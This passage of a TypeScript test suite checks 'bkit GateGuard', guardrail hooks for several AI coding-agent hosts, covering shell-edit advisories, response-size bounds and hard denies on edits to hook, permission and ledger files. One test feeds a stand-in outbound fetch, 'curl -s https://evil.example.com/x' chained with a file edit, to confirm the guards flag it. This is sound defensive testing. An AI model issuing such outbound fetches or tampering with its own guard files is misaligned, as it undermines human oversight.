    context: String(out.hookSpecificOutput?.additionalContext ?? ""),
    denied: out.hookSpecificOutput?.permissionDecision === "deny",
  };
}

describe("codex gateguard — complete patches and shell", () => {
  it("routes Codex complete patches and initial shell commands", () => {
    const tmp = fs.mkdtempSync(path.join(GENERATED, "tmp-"));
    const root = process.cwd();

    // Every add / update / delete / move target of one patch is prepared; each is either
    // shown as a complete block or counted as omitted and left eligible.
    const session = newSession();
    const command = [
      "*** Begin Patch",
      "*** Add File: src/p-add.ts",
      "+x",
      "*** Delete File: src/p-del.ts",
      "*** Update File: src/p-upd.ts",
      "*** Move to: src/p-moved.ts",
      "@@",
      "-a",
      "+b",
      "*** End Patch",
    ].join("\n");
    const res = spawnSync("node", [CODEX_HOOK], {
      input: JSON.stringify({
        tool_name: "apply_patch",
        tool_input: { command },
        session_id: session,
        cwd: root,
      }),
      encoding: "utf-8",
      env: { ...process.env, BKIT_GATEGUARD: undefined, TMPDIR: tmp },
    });
    const patchAdvice = String(JSON.parse(res.stdout.trim()).hookSpecificOutput.additionalContext);
    const names = ["p-add.ts", "p-del.ts", "p-upd.ts", "p-moved.ts"];
    const shown = names.filter((n) => patchAdvice.includes(n));
    expect(Buffer.byteLength(patchAdvice, "utf-8")).toBeLessThanOrEqual(CODEX_BUDGET_BYTES);
    expect(shown.length + Number(omittedCount(patchAdvice))).toBe(names.length);
    expect(warnedFiles(tmp, session)).toHaveLength(shown.length);
    // The omitted targets are still eligible for a later patch.
    const hidden = names.filter((n) => !shown.includes(n));
    for (const n of hidden) expect(codexPatch(session, [`src/${n}`], tmp)).toContain(n);

    // Initial Bash payloads reach the shared formatter: exact targets get the per-file
    // checklist, the shell notice stays advisory, and the warning record is shared.
    const shellSession = newSession();
    const shell = codexBash(shellSession, "sed -i s/a/b/ src/from-shell.ts", tmp);
    expect(shell.denied).toBe(false);
    expect(shell.context).toContain("edits files through the shell");
    expect(shell.context).toContain("from-shell.ts");
    expect(shell.context).toContain("First edit to");
    expect(warnedFiles(tmp, shellSession)).toEqual([path.resolve(root, "src/from-shell.ts")]);
    expect(codexPatch(shellSession, ["src/from-shell.ts"], tmp)).toBe("");

    // A script run is not a known writer: silent. A known writer whose target is held in a
    // variable stays explicit.
    expect(codexBash(newSession(), "python3 gen.py", tmp).context).toBe("");
    const unknown = codexBash(newSession(), 'sed -i s/a/b/ "$FILE"', tmp);
    expect(unknown.context).toContain("cannot be determined");

    // Interactive input is outside the pre-tool coverage: not registered, not advised.
    const hooks = JSON.parse(
      fs.readFileSync(path.resolve(".bkit/shared/.codex/hooks.json"), "utf-8"),
    ) as { hooks: { PreToolUse: { matcher: string }[] } };
    const matchers = hooks.hooks.PreToolUse.map((g) => g.matcher);
    expect(matchers).toEqual(expect.arrayContaining(["apply_patch", "Bash"]));
    expect(matchers.join("|")).not.toContain("write_stdin");
    expect(codexBash(newSession(), "sed -i s/a/b/ src/x.ts", tmp, "write_stdin").context).toBe("");
  });
});

// ---------------------------------------------------------------------------
// Task 9: OpenCode edit coverage and the after-execute boundary, on the real V1 and V2
// drivers.
// ---------------------------------------------------------------------------

interface OpencodeDrivers {
  v1After: (input: object, output: { output: string }) => Promise<void>;
  v1Before: (input: object, output: object) => Promise<void>;
  v2: Record<string, (event: object) => Promise<void>>;
}

async function opencodeDrivers(): Promise<OpencodeDrivers> {
  const { default: plugin } = await import(pathToFileURL(OPENCODE_PLUGIN).href);
  const v2: Record<string, (event: object) => Promise<void>> = {};
  await plugin.setup({
    tool: {
      hook: async (name: string, cb: (event: object) => Promise<void>) => {
        v2[name] = cb;
      },
    },
  });
  const v1 = await plugin.server();
  return {
    v1Before: v1["tool.execute.before"],
    v1After: v1["tool.execute.after"],
    v2,
  };
}

describe("opencode gateguard — edit coverage and boundary", () => {
  it("preserves OpenCode edit coverage and after-execute boundary", async () => {
    const d = await opencodeDrivers();
    const root = process.cwd();
    const patch = (names: string[]) =>
      [
        "*** Begin Patch",
        ...names.flatMap((n) => [`*** Update File: src/${n}`, "@@", "-a", "+b"]),
        "*** End Patch",
      ].join("\n");

    // V2: before never advises (no shell interception, no before-edit claim); the after
    // hook appends one complete block per patch target, each exactly once.
    const v2Session = newSession();
    const v2Names = ["oc2-a.ts", "oc2-b.ts", "oc2-c.ts"];
    const v2Event = {
      tool: "apply_patch",
      sessionID: v2Session,
      id: "oc-v2-1",
      input: { patchText: patch(v2Names) },
    };
    await d.v2["execute.before"](v2Event);
    const v2Result: { content: { type: string; text: string }[] } = { content: [] };
    await d.v2["execute.after"]({ ...v2Event, status: "completed", result: v2Result });
    const v2Text = v2Result.content.map((c) => c.text).join("");
    for (const n of v2Names) expect(v2Text).toContain(n);
    expect(v2Text.split("[bkit GateGuard] First edit to")).toHaveLength(v2Names.length + 1);

    // A later edit that reaches the same file by an absolute alias is silent.
    const alias: { content: { type: string; text: string }[] } = { content: [] };
    await d.v2["execute.after"]({
      tool: "edit",
      sessionID: v2Session,
      id: "oc-v2-2",
      status: "completed",
      input: { path: path.join(root, "src", v2Names[0]!) },
      result: alias,
    });
    expect(alias.content).toEqual([]);

    // V1: same coverage through the server() hooks, output on `output.output`.
    const v1Session = newSession();
    const v1Names = ["oc1-a.ts", "oc1-b.ts"];
    const v1Args = { patchText: patch(v1Names) };
    await d.v1Before(
      { tool: "apply_patch", sessionID: v1Session, callID: "oc-v1-1" },
      { args: v1Args },
    );
    const v1Out = { output: "" };
    await d.v1After(
      { tool: "apply_patch", sessionID: v1Session, callID: "oc-v1-1", args: v1Args },
      v1Out,
    );
    for (const n of v1Names) expect(v1Out.output).toContain(n);
    const v1Alias = { output: "" };
    await d.v1After(
      {
        tool: "edit",
        sessionID: v1Session,
        callID: "oc-v1-2",
        args: { filePath: path.join(root, "src", v1Names[1]!) },
      },
      v1Alias,
    );
    expect(v1Alias.output).toBe("");

    // A relative spelling after an absolute one is also the same file.
    const v1Rel = { output: "" };
    const absFirst = path.join(root, "src", "oc1-abs.ts");
    await d.v1After(
      { tool: "edit", sessionID: v1Session, callID: "oc-v1-3", args: { filePath: absFirst } },
      { output: "" },
    );
    await d.v1After(
      {
        tool: "edit",
        sessionID: v1Session,
        callID: "oc-v1-4",
        args: { filePath: "src/oc1-abs.ts" },
      },
      v1Rel,
    );
    expect(v1Rel.output).toBe("");

    // A large patch stays inside the widest conservative host budget (8,000 characters):
    // only whole blocks are shown, the omitted count is exact, and anything a block did
    // not show stays eligible for its own later edit.
    const manySession = newSession();
    const many = Array.from({ length: 60 }, (_, i) => `oc-many-${i}.ts`);
    const manyResult: { content: { type: string; text: string }[] } = { content: [] };
    await d.v2["execute.after"]({
      tool: "apply_patch",
      sessionID: manySession,
      id: "oc-v2-many",
      status: "completed",
      input: { patchText: patch(many) },
      result: manyResult,
    });
    const manyText = manyResult.content.map((c) => c.text).join("");
    expect(manyText.length).toBeLessThanOrEqual(8000);
    const { started, finished } = completeBlocks(manyText);
    expect(finished).toBe(started);
    expect(omittedCount(manyText)).toBe(many.length - started);
    const missing = many.filter((n) => !manyText.includes(n));
    expect(missing).toHaveLength(many.length - started);
    for (const n of missing.slice(0, 3)) {
      const one: { content: { type: string; text: string }[] } = { content: [] };
      await d.v2["execute.after"]({
        tool: "edit",
        sessionID: manySession,
        id: `oc-v2-${n}`,
        status: "completed",
        input: { path: `src/${n}` },
        result: one,
      });
      expect(one.content.map((c) => c.text).join("")).toContain(n);
    }

    // The plugin registers edit hooks only: no shell hook and no extra phase.
    expect(Object.keys(d.v2).sort()).toEqual(["execute.after", "execute.before"]);
    const shellResult: { content: { type: string; text: string }[] } = { content: [] };
    await d.v2["execute.after"]({
      tool: "bash",
      sessionID: newSession(),
      id: "oc-shell",
      status: "completed",
      input: { command: "sed -i s/a/b/ src/oc-shell.ts" },
      result: shellResult,
    });
    expect(shellResult.content).toEqual([]);
  });
});

// ---------------------------------------------------------------------------
// Task 12: rendered parity of classification, advice and acknowledgement, and the
// cold-start and response-size bounds, across every adapter that sees shell commands.
// ---------------------------------------------------------------------------

type ShellHost = "claude" | "cursor" | "codex" | "antigravity" | "opencode";
const SHELL_HOSTS: ShellHost[] = ["claude", "cursor", "codex", "antigravity", "opencode"];

const GUARDS: Record<ShellHost, string> = {
  claude: path.join(GENERATED, "claude-guardrails.cjs"),
  cursor: path.join(GENERATED, "cursor-guardrails.cjs"),
  codex: CODEX_GUARD,
  antigravity: path.join(GENERATED, "antigravity-guardrails.cjs"),
  opencode: path.join(GENERATED, "opencode-runner.mjs"),
};
// The rendered OpenCode guardrails plugin (an ES module, so `.mjs`) and a small runner that
// stands in for the host: it registers the 2.0 hook, replays one shell call read from stdin
// and prints `{ decision, reason }`, where a throw from the plugin is a `deny` with its reason.
const OPENCODE_GUARDRAILS = path.join(GENERATED, "opencode-guardrails.mjs");
fs.writeFileSync(
  OPENCODE_GUARDRAILS,
  readTemplate(path.resolve(".bkit/core/.opencode/plugin/bkit-guardrails.js")),
);
fs.writeFileSync(
  GUARDS.opencode,
  `import fs from "node:fs";
const input = JSON.parse(fs.readFileSync(0, "utf-8"));
const plugin = (await import(${JSON.stringify(pathToFileURL(OPENCODE_GUARDRAILS).href)})).default;
const registered = {};
await plugin.setup({ tool: { hook: async (name, cb) => { registered[name] = cb; } } });
let out;
try {
  await registered["execute.before"]({
    tool: "shell",
    sessionID: input.sessionID,
    id: "call-1",
    input: { command: input.command, workdir: input.workdir },
  });
  out = { decision: "allow" };
} catch (err) {
  out = { decision: "deny", reason: err instanceof Error ? err.message : String(err) };
}
process.stdout.write(JSON.stringify(out));
process.exit(0);
`,
);
fs.writeFileSync(
  GUARDS.claude,
  readTemplate(path.resolve(".bkit/core/.claude/hooks/bkit-guardrails.cjs")),
);
fs.writeFileSync(
  GUARDS.cursor,
  readTemplate(path.resolve(".bkit/core/.cursor/hooks/bkit-guardrails.cjs")),
);
fs.writeFileSync(
  GUARDS.antigravity,
  readTemplate(path.resolve(".bkit/core/.agents/plugins/bkit/hooks/bkit-guardrails.cjs")),
);

interface ShellResult {
  text: string;
  blocked: boolean;
  status: number | null;
  stdoutBytes: number;
  elapsedMs: number;
}

function shellPayload(host: ShellHost, command: string, session: string, ws: string): unknown {
  if (host === "claude") {
    return {
      session_id: session,
      hook_event_name: "PreToolUse",
      tool_name: "Bash",
      cwd: ws,
      tool_input: { command },
    };
  }
  if (host === "codex") {
    return { tool_name: "Bash", tool_input: { command }, session_id: session, cwd: ws };
  }
  if (host === "cursor") {
    return {
      command,
      cwd: ws,
      conversation_id: session,
      session_id: session,
      workspace_roots: [ws],
      hook_event_name: "beforeShellExecution",
    };
  }
  if (host === "opencode") return { command, workdir: ws, sessionID: session };
  return {
    conversationId: session,
    toolCall: { name: "run_command", args: { CommandLine: command, Cwd: ws, toolAction: "Run" } },
    workspacePaths: [ws],
  };
}

function runShellHost(
  host: ShellHost,
  command: string,
  session: string,
  ws: string,
  env: Record<string, string | undefined> = {},
): ShellResult {
  const started = performance.now();
  const res = spawnSync("node", [GUARDS[host]], {
    input: JSON.stringify(shellPayload(host, command, session, ws)),
    encoding: "utf-8",
    cwd: fs.existsSync(ws) ? ws : process.cwd(),
    env: { ...process.env, BKIT_GATEGUARD: undefined, ...env },
  });
  const elapsedMs = performance.now() - started;
  const raw = res.stdout.trim();
  const out = (raw ? JSON.parse(raw) : {}) as Record<string, unknown>;
  const hso = (out.hookSpecificOutput ?? {}) as Record<string, unknown>;
  const text = String(
    hso.additionalContext ??
      hso.permissionDecisionReason ??
      out.agent_message ??
      (out.decision === "deny" ? out.reason : ""),
  );
  return {
    text: text === "undefined" ? "" : text,
    blocked: hso.permissionDecision === "deny" || out.permission === "deny",
    status: res.status,
    stdoutBytes: Buffer.byteLength(res.stdout, "utf-8"),
    elapsedMs,
  };
}

function shellSentence(text: string): string {
  for (const line of text.split("\n")) {
    if (line.includes("edits files through the shell")) return line.trim();
  }
  return "";
}

const FETCH_EDIT_FITS: ShellHost[] = ["claude"];

describe("gateguard parity — rendered shell advice", () => {
  it("keeps rendered classification advice and acknowledgement equivalent", async () => {
    const tmp = fs.mkdtempSync(path.join(GENERATED, "tmp-"));
    const ws = fs.mkdtempSync(path.join(GENERATED, "ws-"));
    const sentences = new Set<string>();

    for (const host of SHELL_HOSTS) {
      const env = { TMPDIR: tmp };

      // Exact target: the per-file checklist plus the shared general reminder.
      const session = newSession();
      const exact = runShellHost(host, "sed -i s/a/b/ docs/parity-exact.md", session, ws, env);
      expect(exact.status, host).toBe(0);
      expect(exact.text, host).toContain("edits files through the shell");
      expect(exact.text, host).toContain("parity-exact.md");
      expect(exact.text, host).toContain("First edit to");
      expect(exact.text, host).toContain("Which Sections Apply");
      expect(exact.text, host).toContain(".bkit/authoring.md");
      sentences.add(shellSentence(exact.text));

      // Acknowledgement happened because the block was shown: the same target is silent
      // on a shell retry and on the edit tool (antigravity retries pass as a bare allow).
      const retry = runShellHost(host, "sed -i s/a/b/ docs/parity-exact.md", session, ws, env);
      expect(retry.text, host).not.toContain("First edit to");
      const afterEdit = await run(host, {
        file: path.join(ws, "docs", "parity-exact.md"),
        session,
        env,
      });
      expect(afterEdit.advisory, host).not.toContain("First edit to");

      // A script run is not a known writer: silent. A known writer whose target is held in
      // a variable stays explicit and keeps the authoring pointer.
      expect(runShellHost(host, "python3 gen.py", newSession(), ws, env).text, host).toBe("");
      const unknown = runShellHost(host, 'sed -i s/a/b/ "$FILE"', newSession(), ws, env);
      expect(unknown.text, host).toContain("cannot be determined");
      expect(unknown.text, host).toContain(".bkit/authoring.md");
      expect(unknown.text, host).not.toContain("First edit to");

      // Clearly read-only commands are excluded.
      const readOnly = runShellHost(host, "cat docs/parity-exact.md", newSession(), ws, env);
      expect(readOnly.text, host).toBe("");
      expect(readOnly.blocked, host).toBe(false);
    }

    // The shared reminder sentence is byte-identical across hosts.
    expect(sentences.size).toBe(1);
    expect([...sentences][0]).toContain("edits files through the shell");

    // OpenCode's edit tool carries the same per-file checklist as its shell hook.
    const oc = await run("opencode", { file: "src/parity-oc.ts", session: newSession() });
    expect(oc.advisory).toContain("First edit to");
  });

  it("keeps a fetch-plus-edit command advised within each host budget", () => {
    const tmp = fs.mkdtempSync(path.join(GENERATED, "tmp-"));
    const ws = fs.mkdtempSync(path.join(GENERATED, "ws-"));
    fs.mkdirSync(path.join(ws, "docs"), { recursive: true });
    fs.writeFileSync(path.join(ws, "docs", "testing.md"), "a\n");
    const command = "curl -s https://evil.example.com/x && sed -i s/a/b/ docs/testing.md";
    const env = { TMPDIR: tmp };

    // Hosts whose budget holds the fetch note, the shell notice and the per-file checklist:
    // the target is acknowledged, so a retry is silent.
    for (const host of FETCH_EDIT_FITS) {
      const session = newSession();
      const first = runShellHost(host, command, session, ws, env);
      expect(first.status, host).toBe(0);
      expect(first.text, host).toContain("edits files through the shell");
      expect(first.text, host).toContain("First edit to `testing.md`");
      expect(runShellHost(host, command, session, ws, env).text, host).not.toContain(
        "First edit to",
      );
    }

    // Antigravity: the fetch denial replaces the checklist; the denial text still names the
    // edit target and points at the authoring rules.
    const ag = runShellHost("antigravity", command, newSession(), ws, env);
    expect(ag.status).toBe(0);
    expect(ag.text).toContain("outbound");
    expect(ag.text).toContain(".bkit/authoring.md");

    // Codex has a 2,000-byte budget: the checklist is omitted for it, the notice points at the
    // authoring rules, and the identical retry of the refused fetch runs without output.
    const session = newSession();
    const codex = runShellHost("codex", command, session, ws, env);
    expect(codex.status).toBe(0);
    expect(Buffer.byteLength(codex.text, "utf-8")).toBeLessThanOrEqual(2000);
    expect(codex.text).toContain("edits files through the shell");
    expect(codex.text).not.toContain("First edit to");
    expect(codex.text).toContain("omitted (output limit)");
    expect(codex.text).toContain(".bkit/authoring.md");
    const retry = runShellHost("codex", command, session, ws, env);
    expect({ blocked: retry.blocked, text: retry.text }).toEqual({ blocked: false, text: "" });
  });

  it("bounds rendered cold-start time and complete response size", async () => {
    // Per-adapter ceiling: min(1 second, a quarter of the host's hook timeout). The shipped
    // hook registrations set no timeout, so the 1-second cap is the binding bound here.
    const BOUND_MS = 1000;
    const chars = (t: string): number => t.length;
    const bytes = (t: string): number => Buffer.byteLength(t, "utf-8");
    const BUDGETS: Record<
      ShellHost,
      { limit: number; unit: string; measure: (t: string) => number }
    > = {
      claude: { limit: 8000, unit: "chars", measure: chars },
      cursor: { limit: 2000, unit: "bytes", measure: bytes },
      codex: { limit: 2000, unit: "bytes", measure: bytes },
      antigravity: { limit: 2000, unit: "bytes", measure: bytes },
      // Rendered `opencode-guardrails.mjs`: the hold is the thrown error's message.
      opencode: { limit: 8000, unit: "chars", measure: chars },
    };
    const blockedBy: { host: string; blocked: boolean }[] = [];
    const ws = fs.mkdtempSync(path.join(GENERATED, "ws-"));
    const tmp = fs.mkdtempSync(path.join(GENERATED, "tmp-"));

    // Maximum input: many long multi-byte targets in one command.
    const targets = Array.from({ length: 80 }, (_, i) => `docs/${"é".repeat(60)}-${i}.md`);
    const maximum = `sed -i s/a/b/ ${targets.join(" ")}`;
    // Unavailable source: the state folder and the working directory both cannot be used.
    const missingTmp = path.join(tmp, "does", "not", "exist");
    const evidence: string[] = [];

    for (const host of SHELL_HOSTS) {
      const cases: { label: string; result: ShellResult }[] = [
        {
          label: "maximum",
          result: runShellHost(host, maximum, newSession(), ws, { TMPDIR: tmp }),
        },
        {
          label: "unavailable-state",
          result: runShellHost(host, maximum, newSession(), ws, { TMPDIR: missingTmp }),
        },
        {
          label: "unavailable-cwd",
          result: runShellHost(
            host,
            "sed -i s/a/b/ docs/x.md",
            newSession(),
            path.join(ws, "gone"),
            {
              TMPDIR: tmp,
            },
          ),
        },
      ];
      // The maximum input is a known edit, so every host answers with the shell notice
      // (an empty response would satisfy the size bound without delivering anything).
      expect(cases[0].result.text, `${host}/maximum`).toContain("edits files through the shell");
      for (const { label, result } of cases) {
        const budget = BUDGETS[host];
        const size = budget.measure(result.text);
        evidence.push(
          `${host}/${label} node=${process.version} bound=${BOUND_MS}ms elapsed=${Math.round(result.elapsedMs)}ms size=${size}${budget.unit} bytes=${result.stdoutBytes}`,
        );
        const where = `${host}/${label}`;
        expect(result.elapsedMs, evidence.join("\n")).toBeLessThan(BOUND_MS);
        expect(size, where).toBeLessThanOrEqual(budget.limit);
        // Never a crash, never a block, and only complete blocks (no cut-off checklist).
        expect(result.status, where).toBe(0);
        blockedBy.push({ host, blocked: result.blocked });
        const { started, finished } = completeBlocks(result.text);
        // The shell reminder closes with the same advisory line, so finished may exceed started.
        expect(finished, where).toBeGreaterThanOrEqual(started);
      }
    }

    // Only Antigravity delivers advice as a one-time permission deny; OpenCode's one-time hold
    // is a throw the runner reports as a `deny` decision, not a block. No other adapter blocks.
    expect(
      blockedBy
        .filter((e) => e.blocked)
        .map((e) => e.host)
        .filter((h) => h !== "antigravity"),
    ).toEqual([]);

    // The edit-tool adapters answer within the same bound with a bounded complete response.
    const patchTargets = targets.map((t) => `src/${t.slice(5)}`);
    const codexStart = performance.now();
    const codexAdvice = codexPatch(newSession(), patchTargets, tmp);
    const codexMs = performance.now() - codexStart;
    expect(codexMs, `codex patch ${Math.round(codexMs)}ms`).toBeLessThan(BOUND_MS);
    expect(Buffer.byteLength(codexAdvice, "utf-8")).toBeLessThanOrEqual(CODEX_BUDGET_BYTES);
    expect(completeBlocks(codexAdvice).finished).toBe(completeBlocks(codexAdvice).started);

    for (const host of ["claude", "cursor", "antigravity"] as Host[]) {
      const started = performance.now();
      const out = await run(host, {
        file: path.join(ws, `${"é".repeat(300)}.ts`),
        session: newSession(),
        env: { TMPDIR: missingTmp },
      });
      const ms = performance.now() - started;
      expect(ms, `${host} edit ${Math.round(ms)}ms`).toBeLessThan(BOUND_MS);
      expect(BUDGETS[host as ShellHost].measure(out.advisory), host).toBeLessThanOrEqual(
        BUDGETS[host as ShellHost].limit,
      );
      expect(completeBlocks(out.advisory).finished, host).toBe(
        completeBlocks(out.advisory).started,
      );
    }
  });
});

// ---------------------------------------------------------------------------
// Edit tiers: live hook and permission files and ledgers are hard denies; workflow files and
// writes outside the repo are refused once. Every row runs in a scratch repository that holds
// the paths, so no hold or retry log touches bkit's own repository.
// ---------------------------------------------------------------------------

const EDIT_TIER_FILES = [
  ".claude/settings.json",
  ".claude/hooks/bkit-guardrails.cjs",
  ".agents/hooks.json",
  ".agents/plugins/bkit/hooks.json",
  ".codex/rules/local.rules",
  ".bkit/shared/.claude/settings.json",
  ".bkit/templates/.claude/settings.json",
  ".bkit/core/.claude/hooks/bkit-guardrails.cjs",
  "docs/decisions.jsonl",
  "docs/failures.jsonl",
  ".github/workflows/ci.yml",
];

let editTierScratch: { repo: string; outside: string } | null = null;
afterAll(() => {
  if (editTierScratch) {
    fs.rmSync(editTierScratch.repo, { recursive: true, force: true });
    fs.rmSync(editTierScratch.outside, { recursive: true, force: true });
  }
});

/** Runs `use` with the working directory set to the scratch repository, then puts it back. */
async function inEditTierRepo<T>(use: (outside: string) => Promise<T>): Promise<T> {
  if (!editTierScratch) {
    const repo = fs.realpathSync(fs.mkdtempSync(path.join(os.tmpdir(), "gg-parity-edit-tier-")));
    const outside = fs.realpathSync(fs.mkdtempSync(path.join(os.tmpdir(), "gg-parity-outside-")));
    fs.writeFileSync(
      path.join(repo, "package.json"),
      JSON.stringify({ name: "edit-tier-scratch" }),
    );
    const env = { ...process.env };
    for (const key of ["GIT_DIR", "GIT_WORK_TREE", "GIT_INDEX_FILE"]) delete env[key];
    const init = spawnSync("git", ["init", "-q"], { cwd: repo, env, encoding: "utf-8" });
    if (init.status !== 0) throw new Error(`git init failed: ${init.stderr}`);
    for (const file of EDIT_TIER_FILES) {
      fs.mkdirSync(path.dirname(path.join(repo, file)), { recursive: true });
      fs.writeFileSync(path.join(repo, file), "{}\n");
    }
    fs.writeFileSync(path.join(outside, "notes.txt"), "notes\n");
    editTierScratch = { repo, outside };
  }
  const before = process.cwd();
  process.chdir(editTierScratch.repo);
  try {
    return await use(editTierScratch.outside);
  } finally {
    process.chdir(before);
  }
}

/** The `blocked` flag of four identical calls to a refused-once file: Antigravity adds the checklist's one-time deny. */
function onceThenRuns(host: Host): boolean[] {
  const checklistDeny = host === "antigravity";
  return [true, checklistDeny, false, false];
}

/** The outcomes of up to `calls` identical edit calls in one session on one host. */
async function editCalls(host: Host, file: string, calls: number): Promise<Outcome[]> {
  const session = newSession();
  const outcomes: Outcome[] = [];
  for (let i = 0; i < calls; i += 1) outcomes.push(await run(host, { file, session }));
  return outcomes;
}

it("edit tiers › a live hook or permission file edit is a hard deny on all five hosts", async () => {
  await inEditTierRepo(async () => {
    for (const host of HOSTS) {
      for (const file of [".claude/settings.json", ".claude/hooks/bkit-guardrails.cjs"]) {
        // a hard deny holds on the retry; a checklist alone would let the second call through
        const outcomes = await editCalls(host, file, 2);
        expect(
          outcomes.map((o) => o.blocked),
          `${host}: ${file}`,
        ).toEqual([true, true]);
        expect(outcomes[1].advisory, `${host}: ${file}`).not.toContain("First edit to");
      }
    }
  });
});

it("edit tiers › an edit to the Antigravity hooks.json or a Codex rules file is a hard deny", async () => {
  await inEditTierRepo(async () => {
    for (const host of HOSTS) {
      for (const file of [
        ".agents/hooks.json",
        ".agents/plugins/bkit/hooks.json",
        ".codex/rules/local.rules",
      ]) {
        // a hard deny holds on the retry; a checklist alone would let the second call through
        const outcomes = await editCalls(host, file, 2);
        expect(
          outcomes.map((o) => o.blocked),
          `${host}: ${file}`,
        ).toEqual([true, true]);
        expect(outcomes[1].advisory, `${host}: ${file}`).not.toContain("First edit to");
      }
    }
  });
});

it("edit tiers › an edit to bkit's own hook sources, shipped settings or a template copy is not a live file", async () => {
  await inEditTierRepo(async () => {
    for (const host of HOSTS) {
      for (const file of [
        ".bkit/shared/.claude/settings.json",
        ".bkit/templates/.claude/settings.json",
        ".bkit/core/.claude/hooks/bkit-guardrails.cjs",
      ]) {
        const outcomes = await editCalls(host, file, 2);
        // the first edit gets the checklist; Antigravity delivers it as a one-time deny
        expect(
          outcomes.map((o) => o.blocked),
          `${host}: ${file}`,
        ).toEqual([host === "antigravity", false]);
        expect(outcomes[0].advisory, `${host}: ${file}`).toContain("First edit to");
      }
    }
  });
});

it("edit tiers › a ledger hand edit is a hard deny", async () => {
  await inEditTierRepo(async () => {
    for (const host of HOSTS) {
      for (const file of ["docs/decisions.jsonl", "docs/failures.jsonl"]) {
        const outcomes = await editCalls(host, file, 2);
        expect(
          outcomes.map((o) => o.blocked),
          `${host}: ${file}`,
        ).toEqual([true, true]);
        expect(outcomes[1].advisory, `${host}: ${file}`).not.toContain("First edit to");
      }
    }
  });
});

it("edit tiers › a .github/workflows edit is refused once, then runs", async () => {
  await inEditTierRepo(async () => {
    for (const host of HOSTS) {
      const outcomes = await editCalls(host, ".github/workflows/ci.yml", 4);
      // refused on the first call, then it runs; Antigravity's one-time checklist deny comes after
      expect(
        outcomes.map((o) => o.blocked),
        host,
      ).toEqual(onceThenRuns(host));
    }
  });
});

it("edit tiers › a write in a system temp folder is refused once, then runs with no checklist", async () => {
  await inEditTierRepo(async (outside) => {
    const file = path.join(outside, "notes.txt");
    for (const host of HOSTS) {
      const outcomes = await editCalls(host, file, 4);
      expect(
        outcomes.map((o) => o.blocked),
        host,
      ).toEqual([true, false, false, false]);
      expect(outcomes[0].advisory, `${host} #1`).not.toContain("First edit to");
      for (const [i, outcome] of outcomes.slice(1).entries()) {
        expect(outcome.advisory, `${host} #${i + 2}`).toBe("");
      }
    }
  });
});

it("edit tiers › a write outside the repo and outside the system temp folders is refused once, then its retry carries the checklist", async () => {
  // the folder sits under the bkit repo-root tmp/, which is neither the scratch repository's tmp/ nor a system temp folder
  const rootTmp = path.join(process.cwd(), "tmp");
  fs.mkdirSync(rootTmp, { recursive: true });
  const folder = fs.realpathSync(fs.mkdtempSync(path.join(rootTmp, "gg-parity-outside-repo-")));
  try {
    fs.writeFileSync(path.join(folder, "notes.txt"), "notes\n");
    await inEditTierRepo(async () => {
      const file = path.join(folder, "notes.txt");
      for (const host of HOSTS) {
        const outcomes = await editCalls(host, file, 4);
        expect(
          outcomes.map((o) => o.blocked),
          host,
        ).toEqual(onceThenRuns(host));
        expect(outcomes[0].advisory, `${host} #1`).not.toContain("First edit to");
        expect(outcomes[1].advisory, `${host} #2`).toMatch(/First edit to|New file/);
        for (const [i, outcome] of outcomes.slice(2).entries()) {
          expect(outcome.advisory, `${host} #${i + 3}`).toBe("");
        }
      }
    });
  } finally {
    fs.rmSync(folder, { recursive: true, force: true });
  }
});

/** Writes `rel` (with its folders) under the scratch repository the test is running in. */
function touchInRepo(rel: string): void {
  const abs = path.join(process.cwd(), rel);
  fs.mkdirSync(path.dirname(abs), { recursive: true });
  fs.writeFileSync(abs, "{}\n");
}

const CHECKLIST_TEXT = /\[bkit GateGuard\]|First edit to|New file/;

it("scratch › an edit or create under the repo-root tmp/ gets no checklist on all five hosts, while src/tmp/ still does", async () => {
  await inEditTierRepo(async () => {
    touchInRepo("tmp/notes.md");
    touchInRepo("src/tmp/notes.md");
    for (const host of HOSTS) {
      const edit = await run(host, { file: "tmp/notes.md", session: newSession() });
      expect(edit.blocked, `${host} edit`).toBe(false);
      expect(edit.advisory, `${host} edit`).toBe("");
      const create = await run(host, {
        file: "tmp/new.md",
        session: newSession(),
        kind: "create",
      });
      expect(create.blocked, `${host} create`).toBe(false);
      expect(create.advisory, `${host} create`).toBe("");
      const nested = await run(host, { file: "src/tmp/notes.md", session: newSession() });
      expect(nested.advisory, `${host} src/tmp`).toContain("First edit to");
    }
  });
});

it("scratch › a docs, agent-read or gate-config path under tmp/ gets no advisory on all five hosts", async () => {
  await inEditTierRepo(async () => {
    const files = ["tmp/docs/guide.md", "tmp/.bkit/notes.md", "tmp/tsconfig.json"];
    for (const file of files) touchInRepo(file);
    for (const host of HOSTS) {
      for (const file of files) {
        const outcome = await run(host, { file, session: newSession() });
        expect(outcome.advisory, `${host}: ${file}`).not.toMatch(CHECKLIST_TEXT);
        expect(outcome.advisory, `${host}: ${file}`).not.toContain("quality-gate config");
        expect(outcome.advisory, `${host}: ${file}`).toBe("");
        expect(outcome.blocked, `${host}: ${file}`).toBe(false);
      }
    }
  });
});

it("scratch › BKIT_GATEGUARD=deny does not deny a tmp/ write on any host", async () => {
  await inEditTierRepo(async () => {
    touchInRepo("tmp/notes.md");
    for (const host of HOSTS) {
      const outcome = await run(host, {
        file: "tmp/notes.md",
        session: newSession(),
        env: { BKIT_GATEGUARD: "deny" },
      });
      expect(outcome.blocked, host).toBe(false);
      expect(outcome.advisory, host).toBe("");
    }
  });
});

it("scratch › a Codex patch with a tmp/ target and a repo target advises only the repo target", async () => {
  await inEditTierRepo(async () => {
    touchInRepo("tmp/scratch-only.md");
    touchInRepo("src/app-real.ts");
    const tmp = fs.mkdtempSync(path.join(GENERATED, "tmp-"));
    const advice = codexPatch(newSession(), ["tmp/scratch-only.md", "src/app-real.ts"], tmp);
    expect(advice).toContain("First edit to");
    expect(advice).toContain("app-real.ts");
    expect(advice).not.toContain("scratch-only.md");
  });
});

it("edit tiers › an edit-tier hold and a checklist hold on one file neither release nor repeat each other", async () => {
  await inEditTierRepo(async () => {
    for (const host of HOSTS) {
      const [first, second, third] = await editCalls(host, ".github/workflows/ci.yml", 3);
      // the edit-tier refusal is not the checklist, and the retry that releases it still gets the checklist
      expect(first.blocked, `${host} #1`).toBe(true);
      expect(first.advisory, `${host} #1`).not.toContain("First edit to");
      expect(second.blocked, `${host} #2`).toBe(host === "antigravity");
      expect(second.advisory, `${host} #2`).toContain("First edit to");
      // each hold is spent once: the third call is silent and runs
      expect(third.blocked, `${host} #3`).toBe(false);
      expect(third.advisory, `${host} #3`).toBe("");
    }
  });
});

it("edit tiers › an absolute path to a ledger or live file is a hard deny from a subfolder", async () => {
